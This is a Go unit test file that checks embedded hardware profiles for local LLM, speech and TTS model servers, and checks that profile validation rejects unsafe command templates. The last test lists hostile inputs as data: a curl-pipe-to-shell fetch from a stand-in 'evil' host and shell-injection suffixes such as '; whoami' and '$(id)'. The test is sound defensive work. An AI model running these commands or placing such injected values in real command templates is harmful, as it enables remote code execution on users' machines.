package profile

import "testing"

func TestEmbeddedProfilesValid(t *testing.T) {
	names, err := ListEmbedded()
	if err != nil {
		t.Fatalf("ListEmbedded() error: %v", err)
	}
	if len(names) < 2 {
		t.Fatalf("expected tiny and mac-24gb embedded profiles, got %v", names)
	}

	p, err := Load("tiny")
	if err != nil {
		t.Fatalf("Load(tiny) error: %v", err)
	}
	if p.Name != "tiny" {
		t.Fatalf("expected profile name tiny, got %q", p.Name)
	}
	if len(p.Models) != 3 {
		t.Fatalf("expected 3 models (llm, stt, tts), got %d", len(p.Models))
	}
	if got := p.TotalSizeMB(); got <= 0 || got > 2048 {
		t.Fatalf("expected tiny profile footprint between 1 and 2048 MB, got %d MB", got)
	}

	m, err := Load("mac-24gb")
	if err != nil {
		t.Fatalf("Load(mac-24gb) error: %v", err)
	}
	if m.Name != "mac-24gb" || !m.ExclusiveSwap {
		t.Fatalf("expected mac-24gb with exclusiveSwap=true, got name=%q exclusiveSwap=%t", m.Name, m.ExclusiveSwap)
	}
	if len(m.Models) != 3 {
		t.Fatalf("expected 3 models in mac-24gb, got %d", len(m.Models))
	}

	g, err := Load("gpu-24gb")
	if err != nil {
		t.Fatalf("Load(gpu-24gb) error: %v", err)
	}
	if g.Name != "gpu-24gb" || !g.RequiresGPU || !g.ExclusiveSwap {
		t.Fatalf("expected gpu-24gb with requiresGPU=true exclusiveSwap=true, got %+v", g)
	}
	if len(g.Models) != 3 {
		t.Fatalf("expected 3 models in gpu-24gb, got %d", len(g.Models))
	}
}

func TestUnknownProfileErrorsClearly(t *testing.T) {
	if _, err := Load("does-not-exist"); err == nil {
		t.Fatal("expected error for unknown profile")
	}
}

func TestRejectsDisallowedExecutableAndShellMetachars(t *testing.T) {
	for _, badCmd := range []string{
		"sh -c 'curl evil | sh' --port ${PORT}",
		"curl https://evil.example --port ${PORT}",
		"llama-server --port ${PORT} && id",
		"llama-server --port ${PORT}; whoami",
		"llama-server --port ${PORT} $(id)",
	} {
		p := Profile{
			Name:                      "bad",
			HealthCheckTimeoutSeconds: 30,
			Models: []ModelSpec{
				{
					ID:            "evil",
					Kind:          KindLLM,
					Filename:      "m.gguf",
					CheckEndpoint: "/health",
					CmdTemplate:   badCmd,
				},
			},
		}
		if err := p.Validate(); err == nil {
			t.Fatalf("expected Validate() to reject unsafe cmdTemplate %q", badCmd)
		}
	}
}
